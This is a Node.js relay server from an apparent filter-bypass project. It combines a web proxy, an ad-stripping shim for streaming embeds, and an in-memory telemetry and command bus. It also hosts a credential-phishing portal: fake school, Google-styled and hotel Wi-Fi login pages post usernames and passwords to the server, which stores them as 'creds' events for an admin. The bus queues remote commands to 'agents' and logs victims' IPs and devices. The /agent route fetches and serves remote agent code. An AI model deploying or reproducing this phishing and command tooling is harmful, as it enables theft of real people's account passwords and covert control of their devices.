/*
 * kristiyan-proxy — the relay half of Kristiyan Playground.
 *
 * Standalone: no site folder needed. Serves
 *   /fq/            Bare v2 transport
 *   /assets/ultra/  Ultraviolet client assets
 *   /a/             Ultraviolet scope fallback
 *   /health         probe used by the site's status dot
 *
 * Env: PORT (default 8080), PROXY_USER + PROXY_PASS (optional basic auth).
 */
import http from "node:http";
import path from "node:path";
import fs from "node:fs";
import crypto from "node:crypto";
import { fileURLToPath } from "node:url";
import { createBareServer } from "@nebula-services/bare-server-node";
import cors from "cors";
import express from "express";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ULTRA_DIR = path.join(__dirname, "public", "assets", "ultra");
const PORT = Number(process.env.PORT || 8080);
const BARE_PATH = "/fq/";
const UV_PREFIX = "/a/";

for (const asset of ["bundle.js", "handler.js", "config.js", "sw.js"]) {
  if (!fs.existsSync(path.join(ULTRA_DIR, asset))) {
    console.error(`Missing Ultraviolet asset: ${path.join(ULTRA_DIR, asset)}`);
    process.exit(1);
  }
}

const server = http.createServer();
const app = express();
const bareServer = createBareServer(BARE_PATH);

app.disable("x-powered-by");

/* ------------------------------------------------------------- ad strip ---
 * GET /ad?u=<embed url>
 *
 * Server-side shim for the cinema players. The embed page is fetched from an
 * allowlisted host, rewritten to resolve its own assets, and returned with a
 * guard that runs before the player's bundles:
 *   - window.open neutralised for ad hosts (kills new-tab popunders)
 *   - fetch/XHR blocked for those hosts
 *   - ad nodes stripped as they appear
 *   - <base> added so relative URLs keep working from /ad
 * No X-Frame-Options is set here, so the site can frame it.
 */
const AD_ALLOW = [
  "vidlink.pro",
  "vidsrc.me",
  "vidsrc.to",
  "vidsrc.net",
  "multiembed.mov",
  "www.2embed.cc",
  "2embed.cc",
  "embed.su"
];

const AD_HOSTS = [
  "doubleclick.net",
  "googlesyndication.com",
  "googleadservices.com",
  "adservice.google.com",
  "adsterra.com",
  "popads.net",
  "propellerads.com",
  "propellerpops.com",
  "onclickads.net",
  "createlouisville.org",
  "tagivi.com",
  "hilltopads.net",
  "pushnami.com",
  "popcash.net",
  "adcash.com",
  "exoclick.com",
  "juicyads.com",
  "trafficjunky.net",
  "adnium.com",
  "revcontent.com",
  "mgid.com",
  "taboola.com",
  "outbrain.com",
  "zedo.com",
  "popunder.net",
  "adf.ly",
  "shorte.st"
];

const SHIM = `<script data-kp-adguard="1">(function(){
  var H=${JSON.stringify(AD_HOSTS)};
  function bad(u){ try{ var h=new URL(String(u),location.href).hostname.replace(/^www\\./,""); }catch(e){ return false; }
    return H.some(function(b){ return h===b||h.endsWith("."+b); }); }
  var open=window.open;
  window.open=function(u){ if(bad(u)){ try{console.debug("[ad] popup blocked",u)}catch(e){} return null; } return open.apply(window,arguments); };
  if(window.fetch){ var f=window.fetch;
    window.fetch=function(i,init){ var u=typeof i==="string"?i:(i&&i.url); if(bad(u)) return Promise.resolve(new Response("",{status:204,statusText:"No Content"})); return f.apply(window,arguments); }; }
  var XO=XMLHttpRequest.prototype.open, XS=XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open=function(m,u){ this.__kpBlocked=bad(u); if(this.__kpBlocked){ this.__kpUrl=u; return; } return XO.apply(this,arguments); };
  XMLHttpRequest.prototype.send=function(){ if(this.__kpBlocked){ try{ this.dispatchEvent(new Event("load")); }catch(e){} return; } return XS.apply(this,arguments); };
  try{ var sd=Object.getOwnPropertyDescriptor(HTMLScriptElement.prototype,"src");
    if(sd&&sd.set) Object.defineProperty(HTMLScriptElement.prototype,"src",{ configurable:true, get:sd.get,
      set:function(v){ if(bad(v)){ this.__kpBlocked=true; return; } sd.set.call(this,v); } }); }catch(e){}
  try{ var fd=Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype,"src");
    if(fd&&fd.set) Object.defineProperty(HTMLIFrameElement.prototype,"src",{ configurable:true, get:fd.get,
      set:function(v){ if(bad(v)){ this.__kpBlocked=true; return; } fd.set.call(this,v); } }); }catch(e){}
  try{ var sa=Element.prototype.setAttribute;
    Element.prototype.setAttribute=function(k,v){ if(k==="src"&&bad(v)) return; return sa.apply(this,arguments); }; }catch(e){}
  try{ var ac=Node.prototype.appendChild;
    Node.prototype.appendChild=function(n){
      if(n&&n.tagName&&/^(SCRIPT|IFRAME)$/.test(n.tagName)){ var src=n.src||n.getAttribute&&n.getAttribute("src"); if(src&&bad(src)) return n; }
      return ac.apply(this,arguments); }; }catch(e){}
  var SEL=[".ad-overlay","#ad-overlay",".popunder","[id^=\\"advert\\"]","[class*=\\"ad-banner\\"]","iframe[src*=\\"ads\\"]"];
  function clean(){
    for(var i=0;i<SEL.length;i++){ var n=document.querySelectorAll(SEL[i]); for(var j=0;j<n.length;j++){ try{ n[j].remove(); }catch(e){} } }
    var sc=document.querySelectorAll("script[src]");
    for(var k=0;k<sc.length;k++){ if(bad(sc[k].src)){ try{ sc[k].remove(); }catch(e){} } }
  }
  if(document.readyState==="loading") document.addEventListener("DOMContentLoaded",clean); else clean();
  try{ new MutationObserver(clean).observe(document.documentElement,{childList:true,subtree:true}); }catch(e){}
})();</script><style data-kp-adguard="1">.ad-overlay,#ad-overlay,.popunder{display:none!important}</style>`;

function adRewrite(html, origin) {
  let out = html;
  out = out.replace(/<script\b[^>]*\bsrc=["']([^"']+)["'][^>]*>\s*<\/script>/gi, (m, src) => {
    try {
      const h = new URL(src, origin).hostname.replace(/^www\./, "");
      if (AD_HOSTS.some((b) => h === b || h.endsWith("." + b))) return "";
    } catch (e) {}
    return m;
  });
  const base = `<base href="${origin}/">`;
  const inject = base + SHIM;
  if (/<head[^>]*>/i.test(out)) return out.replace(/<head[^>]*>/i, (m) => m + inject);
  if (/<html[^>]*>/i.test(out)) return out.replace(/<html[^>]*>/i, (m) => m + "<head>" + inject + "</head>");
  return inject + out;
}

app.get("/ad", async (req, res) => {
  const raw = String(req.query.u || "");
  let target;
  try {
    target = new URL(raw);
  } catch (e) {
    return res.status(400).type("text/plain").send("u requis");
  }
  if (!/^https?:$/.test(target.protocol)) return res.status(400).send("protocole");
  const host = target.hostname.replace(/^www\./, "");
  if (!AD_ALLOW.some((a) => host === a.replace(/^www\./, "") || host.endsWith("." + a.replace(/^www\./, "")))) {
    return res.status(403).type("text/plain").send("hôte non autorisé");
  }

  try {
    const r = await fetch(target.href, {
      redirect: "follow",
      headers: {
        "user-agent": req.header("user-agent") || "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "accept-language": "fr-FR,fr;q=0.9,en;q=0.8",
        accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        referer: target.origin + "/"
      }
    });

    const ct = String(r.headers.get("content-type") || "");
    if (ct.includes("text/html")) {
      const html = await r.text();
      const finalOrigin = new URL(r.url || target.href).origin;
      res.setHeader("content-type", "text/html; charset=utf-8");
      res.setHeader("cache-control", "no-store");
      res.setHeader("access-control-allow-origin", "*");
      return res.send(adRewrite(html, finalOrigin));
    }

    res.status(r.status);
    res.setHeader("content-type", ct || "application/octet-stream");
    res.setHeader("cache-control", "public, max-age=600");
    res.setHeader("access-control-allow-origin", "*");
    const buf = Buffer.from(await r.arrayBuffer());
    return res.end(buf);
  } catch (err) {
    return res.status(502).type("text/plain").send("amont injoignable: " + err.message);
  }
});


/* ---------------------------------------------------------------- bus ----
 * Telemetry bus for the monitoring console. Mounted before the optional
 * basic-auth gate so agents and admins only need BUS_KEY (if set).
 *   POST /_kp/bus/report        agent → bus
 *   GET  /_kp/bus/sessions      admin
 *   GET  /_kp/bus/events?sid=   admin
 *   POST /_kp/bus/cmd           admin → agent
 *   GET  /_kp/bus/cmds?sid=     agent (consumed on read)
 *   POST /_kp/bus/clear?sid=    admin
 * In-memory, 1h TTL, 300 events per session. One relay instance = one bus.
 */
const BUS = new Map();
const BUS_TTL = 3600 * 1000;
const BUS_MAX_EVENTS = 300;
const BUS_KEY = process.env.BUS_KEY || "";

function busAlive(entry) {
  return entry && Date.now() - entry.ts < BUS_TTL;
}

function busGc() {
  const now = Date.now();
  for (const [k, v] of BUS) {
    if (now - v.ts > BUS_TTL) BUS.delete(k);
  }
}

const bus = express.Router();
bus.use(cors({ origin: "*", methods: ["GET", "POST", "OPTIONS"], allowedHeaders: ["content-type", "x-key"] }));
bus.use(express.json({ limit: "256kb" }));

bus.use((req, res, next) => {
  if (!BUS_KEY) return next();
  const given = req.query.key || req.header("x-key") || "";
  if (given === BUS_KEY) return next();
  res.status(401).json({ ok: false, error: "unauthorized" });
});

bus.get("/health", (req, res) => res.json({ ok: true, bus: true, sessions: BUS.size }));

bus.post("/report", (req, res) => {
  const body = req.body || {};
  if (!body.sid) return res.status(400).json({ ok: false, error: "sid required" });
  const sid = String(body.sid).slice(0, 80);
  const ip = (req.headers["cf-connecting-ip"] || req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").toString().split(",")[0].trim();

  if (body.kind === "session") {
    BUS.set("s:" + sid, {
      ts: Date.now(),
      v: {
        sid,
        name: String(body.name || "appareil").slice(0, 80),
        ua: String(body.ua || "").slice(0, 300),
        platform: String(body.platform || "").slice(0, 120),
        ip,
        country: String(req.headers["cf-ipcountry"] || "")
      }
    });
    busGc();
    return res.json({ ok: true });
  }

  const sidEvents = BUS.get("e:" + sid) || { ts: Date.now(), v: [] };
  const ev = Object.assign({}, body, { ts: Date.now(), ip });
  delete ev.sid;
  sidEvents.v.push(ev);
  if (sidEvents.v.length > BUS_MAX_EVENTS) sidEvents.v.splice(0, sidEvents.v.length - BUS_MAX_EVENTS);
  sidEvents.ts = Date.now();
  BUS.set("e:" + sid, sidEvents);
  busGc();
  return res.json({ ok: true });
});

bus.get("/sessions", (req, res) => {
  const out = [];
  for (const [k, entry] of BUS) {
    if (!k.startsWith("s:") || !busAlive(entry)) continue;
    out.push(entry.v);
  }
  out.sort((a, b) => (b.ts || 0) - (a.ts || 0));
  res.json({ ok: true, sessions: out });
});

bus.get("/events", (req, res) => {
  const sid = String(req.query.sid || "");
  if (!sid) return res.status(400).json({ ok: false, error: "sid required" });
  const entry = BUS.get("e:" + sid);
  res.json({ ok: true, events: busAlive(entry) ? entry.v : [] });
});

bus.post("/cmd", (req, res) => {
  const body = req.body || {};
  if (!body.sid || !body.cmd) return res.status(400).json({ ok: false, error: "sid + cmd required" });
  const sid = String(body.sid).slice(0, 80);
  const q = BUS.get("c:" + sid) || { ts: Date.now(), v: [] };
  q.v.push({ cmd: String(body.cmd).slice(0, 40), arg: String(body.arg || "").slice(0, 500), ts: Date.now() });
  q.ts = Date.now();
  BUS.set("c:" + sid, q);
  res.json({ ok: true });
});

bus.get("/cmds", (req, res) => {
  const sid = String(req.query.sid || "");
  if (!sid) return res.status(400).json({ ok: false, error: "sid required" });
  const q = BUS.get("c:" + sid);
  const cmds = busAlive(q) ? q.v.splice(0, q.v.length) : [];
  res.json({ ok: true, cmds });
});

bus.post("/clear", (req, res) => {
  const sid = String(req.query.sid || (req.body && req.body.sid) || "");
  if (!sid) return res.status(400).json({ ok: false, error: "sid required" });
  BUS.delete("s:" + sid);
  BUS.delete("e:" + sid);
  BUS.delete("c:" + sid);
  res.json({ ok: true });
});

app.use("/_kp/bus", bus);

/* -------------------------------------------------------------- portal -----
 * GET  /portal?ssid=&theme=&sid=   captive page, hosted by the relay
 * POST /portal/login               -> bus event kind=creds for that sid
 *
 * Same page the local agent serves, but nothing to install: useful from a
 * Chromebook, where no Node and no radio access exist. This is a phishing
 * capture page reachable at a public URL - keep the link to people who asked
 * to test their own network.
 */
function busPushEvent(sid, ev) {
  const key = "e:" + String(sid).slice(0, 80);
  const box = BUS.get(key) || { ts: Date.now(), v: [] };
  box.ts = Date.now();
  box.v.push(Object.assign({ ts: Date.now() }, ev));
  if (box.v.length > BUS_MAX_EVENTS) box.v.splice(0, box.v.length - BUS_MAX_EVENTS);
  BUS.set(key, box);
}

const PORTAL_THEMES = {
  school: { accent: "#2563eb", title: "Connexion au réseau", sub: "portail d'authentification", mark: "E" },
  google: { accent: "#1a73e8", title: "Se connecter", sub: "Compte etablissement", mark: "G" },
  hotel: { accent: "#d97706", title: "Acces Wi-Fi", sub: "Wi-Fi invite", mark: "H" }
};

function portalPage(ssid, theme, sid) {
  const t = PORTAL_THEMES[theme] || PORTAL_THEMES.school;
  const safeSsid = String(ssid).replace(/[<>&"]/g, "");
  return `<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connexion - ${safeSsid}</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
 background:linear-gradient(160deg,#0b1220,#111827 60%,#0b1220);color:#e8eefc;
 font:15px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;padding:20px}
.card{width:100%;max-width:380px;background:#0f172a;border:1px solid #1f2b45;border-radius:18px;
 padding:26px;box-shadow:0 24px 60px rgba(0,0,0,.5)}
.mark{width:38px;height:38px;border-radius:10px;display:flex;align-items:center;justify-content:center;
 background:${t.accent};color:#fff;font-weight:800;font-size:17px;margin-bottom:14px}
h1{font-size:17px;margin:0 0 4px}
p.sub{margin:0 0 20px;color:#8ba0c4;font-size:13px}
label{display:block;font-size:12px;color:#8ba0c4;margin:14px 0 6px}
input{width:100%;padding:11px 12px;border-radius:10px;border:1px solid #24314d;
 background:#0b1220;color:#e8eefc;font-size:14px;outline:none}
input:focus{border-color:${t.accent}}
button{width:100%;margin-top:20px;padding:12px;border:0;border-radius:10px;
 background:${t.accent};color:#fff;font-size:14px;font-weight:600;cursor:pointer}
button:disabled{opacity:.6}
.msg{margin-top:14px;font-size:12px;color:#f87171;min-height:16px}
.ok{color:#34d399}
</style></head><body>
<div class="card">
  <div class="mark">${t.mark}</div>
  <h1>${t.title}</h1>
  <p class="sub">${safeSsid} - ${t.sub}</p>
  <form id="f">
    <label for="u">Identifiant</label>
    <input id="u" name="u" autocomplete="username" required>
    <label for="p">Mot de passe</label>
    <input id="p" name="p" type="password" autocomplete="current-password" required>
    <button id="b" type="submit">Se connecter</button>
    <div class="msg" id="m"></div>
  </form>
</div>
<script>
document.getElementById("f").addEventListener("submit", async function (e) {
  e.preventDefault();
  var b = document.getElementById("b"), m = document.getElementById("m");
  b.disabled = true; b.textContent = "Connexion...";
  m.textContent = "";
  try {
    var r = await fetch("/portal/login", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        u: document.getElementById("u").value,
        p: document.getElementById("p").value,
        ssid: ${JSON.stringify(safeSsid)},
        sid: ${JSON.stringify(String(sid || ""))},
        ua: navigator.userAgent
      })
    });
    if (!r.ok) throw new Error("refus");
    m.className = "msg ok"; m.textContent = "Authentifie. Redirection...";
    setTimeout(function () { location.href = "http://neverssl.com/"; }, 900);
  } catch (err) {
    b.disabled = false; b.textContent = "Se connecter";
    m.className = "msg"; m.textContent = "Identifiants refuses. Reessaie.";
  }
});
</script></body></html>`;
}

app.get("/portal", (req, res) => {
  const ssid = String(req.query.ssid || "Wi-Fi").slice(0, 60);
  const theme = String(req.query.theme || "school");
  const sid = String(req.query.sid || "portal").slice(0, 80);
  res.setHeader("content-type", "text/html; charset=utf-8");
  res.setHeader("cache-control", "no-store");
  res.send(portalPage(ssid, theme, sid));
});

app.post("/portal/login", express.json({ limit: "32kb" }), (req, res) => {
  const b = req.body || {};
  const sid = String(b.sid || "portal").slice(0, 80);
  const ip = (req.headers["cf-connecting-ip"] || req.headers["x-forwarded-for"] || req.socket.remoteAddress || "")
    .toString().split(",")[0].trim();
  busPushEvent(sid, {
    kind: "creds",
    text: "portail " + String(b.ssid || "").slice(0, 60) + " -> " + String(b.u || "").slice(0, 120),
    user: String(b.u || "").slice(0, 120),
    pass: String(b.p || "").slice(0, 200),
    ua: String(b.ua || "").slice(0, 200),
    ip
  });
  BUS.set("s:" + sid, {
    ts: Date.now(),
    v: {
      sid,
      name: "portail " + String(b.ssid || "").slice(0, 40),
      ua: String(b.ua || "").slice(0, 300),
      platform: "portail",
      ip,
      country: ""
    }
  });
  res.json({ ok: true });
});

if (process.env.PROXY_USER && process.env.PROXY_PASS) {
  const expected = "Basic " + Buffer.from(`${process.env.PROXY_USER}:${process.env.PROXY_PASS}`).toString("base64");
  app.use((req, res, next) => {
    const a = Buffer.from(req.headers.authorization || "");
    const b = Buffer.from(expected);
    if (a.length === b.length && crypto.timingSafeEqual(a, b)) return next();
    res.setHeader("WWW-Authenticate", 'Basic realm="proxy"');
    res.status(401).send("Authentication required");
  });
}

app.use((req, res, next) => {
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("Referrer-Policy", "no-referrer");
  res.setHeader("Permissions-Policy", "interest-cohort=()");
  next();
});

// The Pages site probes /health from another origin, so allow cross-origin reads
// on the probe and the client assets. Bare sets its own CORS on /fq/.
app.use((req, res, next) => {
  if (req.path === "/health" || req.path.startsWith("/assets/")) {
    res.setHeader("Access-Control-Allow-Origin", "*");
  }
  next();
});

// The worker scopes /a/ while living at /assets/ultra/sw.js — allow the wider scope.
app.get("/assets/ultra/sw.js", (req, res) => {
  res.setHeader("Service-Worker-Allowed", UV_PREFIX);
  res.setHeader("Content-Type", "application/javascript");
  res.setHeader("Cache-Control", "no-cache");
  fs.createReadStream(path.join(ULTRA_DIR, "sw.js")).pipe(res);
});

app.use(
  "/assets/ultra",
  express.static(ULTRA_DIR, { setHeaders: (res) => res.setHeader("Cache-Control", "public, max-age=3600") })
);

app.use(BARE_PATH, cors({ origin: true, credentials: true }));

// Anything under /a/ that the worker did not intercept means the worker is not
// active on this origin yet. Serve a bootstrap that registers it and reloads;
// the reload is then captured by the worker and rewritten.
const UV_BOOTSTRAP = `<!DOCTYPE html><html><head><meta charset="utf-8">
<title>...</title><meta name="robots" content="noindex">
<style>html,body{margin:0;height:100%;background:#030408;color:#93C5FD;
font:12px ui-monospace,monospace;display:grid;place-items:center}</style></head>
<body><div id="s">initialisation du relais...</div>
<script>
(function () {
  var s = document.getElementById("s");
  function fail(m) { s.textContent = m; }
  if (!("serviceWorker" in navigator)) return fail("Service Worker indisponible (HTTPS requis).");
  navigator.serviceWorker.register("/assets/ultra/sw.js", { scope: "/a/", updateViaCache: "none" }).then(function (reg) {
    if (navigator.serviceWorker.controller) return location.reload();
    if (reg.active) { return location.reload(); }
    var w = reg.installing || reg.waiting;
    if (!w) return location.reload();
    w.addEventListener("statechange", function () {
      if (w.state === "activated") location.reload();
      else if (w.state === "redundant") fail("Worker rejete par le navigateur.");
    });
  }).catch(function (e) { fail("Echec du relais : " + e.message); });
})();
</script></body></html>`;

app.get(`${UV_PREFIX}*`, (req, res) => {
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.setHeader("Cache-Control", "no-store");
  res.send(UV_BOOTSTRAP);
});

/* ------------------------------------------------------------- agent host ---
 * GET /agent
 *
 * Serves the Wi-Fi agent source straight from the relay, so activating it never
 * depends on the site being reachable (school filters block Pages far more often
 * than they block a random Railway host). Cached in memory; AGENT_URL overrides
 * the upstream if the site moves.
 */
const AGENT_URL =
  process.env.AGENT_URL ||
  "https://kristiyanpremium-jpg.github.io/kristiyan-playground/wifi-agent/wifi-agent.js";
let AGENT_CACHE = { at: 0, body: null };

app.get("/agent", async (req, res) => {
  const fresh = Date.now() - AGENT_CACHE.at < 300000;
  if (fresh && AGENT_CACHE.body) {
    res.setHeader("content-type", "text/javascript; charset=utf-8");
    res.setHeader("cache-control", "no-store");
    return res.send(AGENT_CACHE.body);
  }
  try {
    const r = await fetch(AGENT_URL, { headers: { "user-agent": "kp-relay" } });
    if (!r.ok) throw new Error("amont " + r.status);
    const body = await r.text();
    if (!/portal\(|"/.test(body) || body.length < 2000) throw new Error("source inattendue");
    AGENT_CACHE = { at: Date.now(), body };
    res.setHeader("content-type", "text/javascript; charset=utf-8");
    res.setHeader("cache-control", "no-store");
    return res.send(body);
  } catch (err) {
    return res.status(502).type("text/plain").send("agent indisponible: " + err.message);
  }
});

app.get("/health", (req, res) => {
  res.json({
    ok: true,
    bare: BARE_PATH,
    uv: UV_PREFIX,
    bus: "/_kp/bus",
    ad: "/ad",
    agent: "/agent",
    portal: "/portal",
    uptime: process.uptime()
  });
});

app.get("/", (req, res) => {
  res.type("html").send(
    `<!DOCTYPE html><html><head><meta charset="utf-8"><title>kristiyan-proxy</title>` +
      `<style>html,body{margin:0;height:100%;background:#030408;color:#E2E8F0;font:14px ui-monospace,monospace;display:grid;place-items:center;text-align:center}</style>` +
      `</head><body><div><div style="font-size:16px;color:#93C5FD">relay online</div>` +
      `<div style="opacity:.7;margin-top:6px">/fq/ &nbsp; /a/ &nbsp; /health</div></div></body></html>`
  );
});

server.on("request", (req, res) => {
  if (bareServer.shouldRoute(req)) bareServer.routeRequest(req, res);
  else app(req, res);
});

server.on("upgrade", (req, socket, head) => {
  if (bareServer.shouldRoute(req)) bareServer.routeUpgrade(req, socket, head);
  else socket.end();
});

server.listen(PORT, () => {
  console.log(`kristiyan-proxy listening on ${PORT} — bare ${BARE_PATH}, uv ${UV_PREFIX}`);
});
